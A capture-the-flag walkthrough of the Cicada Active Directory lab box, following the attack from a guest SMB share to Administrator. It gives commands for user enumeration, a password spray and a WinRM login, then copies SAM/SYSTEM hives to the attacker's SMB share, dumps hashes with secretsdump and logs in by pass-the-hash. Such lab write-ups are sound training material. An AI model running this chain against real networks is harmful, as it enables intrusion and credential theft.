# Cicada

![Cicada machine card](images/machine.jpg)

## Summary

| | |
|---|---|
| **OS** | Windows |
| **Difficulty** | Easy |
| **IP** | 10.129.231.149 |
| **Date** | 2026-12-14 |

Cicada is an Active Directory box that walks through a realistic credential-discovery chain. A guest-readable SMB share hands out a default domain password, which a password spray maps onto a real account. From there, each account unlocks the next: a password stored in an AD user's description, then a second password hard-coded in a backup script on a share only the next user can read. The last account has WinRM access for the user flag, and holds `SeBackupPrivilege`, which is enough to dump the local SAM and pass the Administrator hash for a full compromise.

> **Attack path:** SMB guest read of `HR` share → leaked default password → RID-cycling user enumeration (`impacket-lookupsid`) → password spray finds `michael.wrightson` → AD description field leaks `david.orelious` password → `DEV` share backup script leaks `emily.oscars` password → WinRM shell (user flag) → `SeBackupPrivilege` dumps SAM/SYSTEM → `secretsdump` recovers Administrator hash → Pass-the-Hash → `Administrator` (root)

## Enumeration

A full TCP SYN scan shows a standard domain-controller fingerprint, so I followed up with service/version detection on the interesting ports.

```bash
nmap -sS --open -Pn -p- -T5 10.129.231.149
nmap -sVC -p 80,445 10.129.231.149
```

![Full port scan](images/nmap-allports.jpg)

![Service and version scan](images/nmap-services.jpg)

The host exposes SMB (445), Kerberos, LDAP, DNS and WinRM (5985) — the classic Windows DC profile. The domain is `cicada.htb` and the host is `CICADA-DC`.

### SMB shares

Guest/null authentication is allowed, so I listed the shares and explored the non-default ones.

```bash
smbclient -L //10.129.231.149/ -N
smbclient //10.129.231.149/HR -N
```

`DEV` returned nothing as guest, but `HR` was readable and contained a single file, `Notice from HR.txt`.

![HR share listing](images/hr-share.jpg)

Reading it reveals the onboarding default password that every new hire is handed before changing it:

![HR notice with default password](images/hr-notice.jpg)

```
Your default password is: Cicada$M6Corpb*@Lp#nZp!8
```

## Exploitation / Foothold

### Enumerating users

A password with no username is only useful once I know who to try it against. `nxc` wouldn't enumerate users here, but `impacket-lookupsid` performed RID cycling against the DC and returned the domain accounts.

```bash
impacket-lookupsid cicada.htb/guest@10.129.231.149 -no-pass
```

![User enumeration via lookupsid](images/lookupsid.jpg)

I collected the human accounts into `users.txt`:

```
administrator
john.smoulder
sarah.dantelia
michael.wrightson
david.orelious
emily.oscars
```

### Password spray

Spraying the leaked default password across every user identifies the one account that never changed it.

```bash
nxc smb 10.129.231.149 -u users.txt -p 'Cicada$M6Corpb*@Lp#nZp!8' -d 'CICADA'
```

![Password spray hit on michael.wrightson](images/password-spray.jpg)

`michael.wrightson` still uses the default password.

### Harvesting the next credential (AD description)

With valid credentials I re-ran domain enumeration. The `--users` module prints each account's description, and one of them is holding a password in plain text.

```bash
nxc smb 10.129.231.149 -u 'michael.wrightson' -p 'Cicada$M6Corpb*@Lp#nZp!8' -d 'CICADA' --users
```

![Password leaked in AD user description](images/ad-metadata-creds.jpg)

The description for `david.orelious` reads *"Just in case I forget my password is aRt$Lp#7t*VQ!3"*:

```
david.orelious:aRt$Lp#7t*VQ!3
```

### Harvesting the next credential (DEV share)

Unlike `michael`, `david.orelious` can read the `DEV` share, which holds a backup PowerShell script with a hard-coded credential.

```bash
smbclient //10.129.231.149/DEV -U 'david.orelious%aRt$Lp#7t*VQ!3'
```

![Backup script leaking emily.oscars password](images/dev-backup-script.jpg)

`Backup_script.ps1` builds a PSCredential for the next account:

```
emily.oscars:Q!3@Lp#M6b*7t*Vt
```

### WinRM shell — user flag

`emily.oscars` is a member of a group that grants remote management, so her credentials work over WinRM.

```bash
evil-winrm -i 10.129.231.149 -u emily.oscars -p 'Q!3@Lp#M6b*7t*Vt'
type C:\Users\emily.oscars.CICADA\Desktop\user.txt
```

![User flag via evil-winrm](images/user-flag.jpg)

## Privilege Escalation

Checking `emily`'s privileges shows `SeBackupPrivilege` is enabled:

```powershell
whoami /priv
```

That privilege allows reading any file on the system, including the registry hives that back the local SAM database. I saved the `SAM` and `SYSTEM` hives and pulled them off the box (evil-winrm is unreliable for large transfers, so I used an SMB share).

```powershell
reg save HKLM\SAM  C:\samOK
reg save HKLM\SYSTEM C:\systemOK
net use \\10.10.15.251\share /u:kali kali
copy C:\systemOK \\10.10.15.251\share\systemOK
copy C:\samOK    \\10.10.15.251\share\samOK
```

On the attacker host, I hosted the share and dumped the hashes offline.

```bash
impacket-smbserver share /tmp/share -smb2support -username kali -password kali
impacket-secretsdump -sam samOK -system systemOK LOCAL
```

![Dumping the Administrator hash with secretsdump](images/secretsdump.jpg)

This recovers the local `Administrator` NT hash. No cracking is needed — WinRM accepts the hash directly in a Pass-the-Hash login.

```bash
evil-winrm -i 10.129.231.149 -u Administrator -H 2b87e7c93a3e8a0ea4a581937016f341
type C:\Users\Administrator\Desktop\root.txt
```

![Root flag via Pass-the-Hash](images/root-flag.jpg)

## Flags

- **User:** `emily.oscars` — `C:\Users\emily.oscars.CICADA\Desktop\user.txt`
- **Root:** `Administrator` — `C:\Users\Administrator\Desktop\root.txt`

## Conclusion and lessons learned

- **Guest-readable shares are an open door.** A single file on the `HR` share leaked the domain's default onboarding password, which is all the chain needed to start.
- **Credentials pile up in the wrong places.** AD description fields and backup scripts are both common hiding spots for plaintext passwords — always enumerate user metadata and read every share each new account can access.
- **Privilege, not a password, can win the box.** `SeBackupPrivilege` let me read the SAM hives without ever being a local admin, and Pass-the-Hash turned the dumped hash into a full Administrator session without cracking anything.
